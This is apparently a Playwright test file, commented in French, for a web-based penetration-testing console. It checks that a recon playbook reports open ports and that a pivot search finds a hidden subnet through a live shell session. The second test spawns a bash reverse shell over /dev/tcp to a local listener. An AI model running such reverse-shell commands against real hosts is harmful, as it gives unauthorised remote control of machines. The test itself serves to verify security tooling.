"""« Rechercher » dans un onglet : ce qui est trouvé remonte au même endroit."""
import os
import subprocess
import time

from playwright.sync_api import expect

from .conftest import free_port, needs_nc


def test_le_playbook_fait_remonter_ses_trouvailles(page, target):
    page.on("dialog", lambda d: d.accept())
    page.evaluate("goTab('recon')")
    page.locator(".pb").filter(has=page.get_by_text("Recon complète", exact=True)).get_by_role("button", name="🔍 Rechercher").click()
    found = page.locator(".found")
    expect(found).to_contain_text("Recon complète")
    expect(found).to_contain_text("/tcp", timeout=30000)                 # les ports du faux nmap
    found.get_by_role("button", name="Masquer").click()
    expect(found).to_have_count(0)


@needs_nc
def test_rechercher_un_pivot_dans_le_shell(page, api, target, tmp_path):
    page.evaluate("goTab('pivot')")
    search = page.get_by_role("button", name="🔍 Rechercher un pivot")
    expect(search).to_be_disabled()                                       # pas encore de shell

    fake = tmp_path / "ip"                                                # la « cible » voit un réseau caché
    fake.write_text('#!/bin/sh\ncase "$*" in *addr*|*" a"*) echo "eth1             UP             172.31.77.2/24";;\n'
                    '*route*) echo "172.31.77.0/24 dev eth1";; esac\n')
    fake.chmod(0o755)
    port = free_port()
    job = api("POST", f"/api/workspaces/{target}/jobs", {"tool": "listener", "values": {"lport": str(port)}})
    time.sleep(1)
    victim = subprocess.Popen(["bash", "-c", f"bash -i >& /dev/tcp/127.0.0.1/{port} 0>&1"],
                              env={**os.environ, "PATH": f"{tmp_path}{os.pathsep}{os.environ['PATH']}"},
                              stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        page.wait_for_function("SH.list.some((s) => s.connected)")
        expect(search).to_be_enabled()
        search.click()
        expect(page.locator(".advice")).to_contain_text("172.31.77.0/24", timeout=60000)
        expect(page.locator(".advice").get_by_role("button").first).to_be_visible()
    finally:
        victim.kill()
        api("DELETE", f"/api/workspaces/{target}/jobs/{job['id']}")
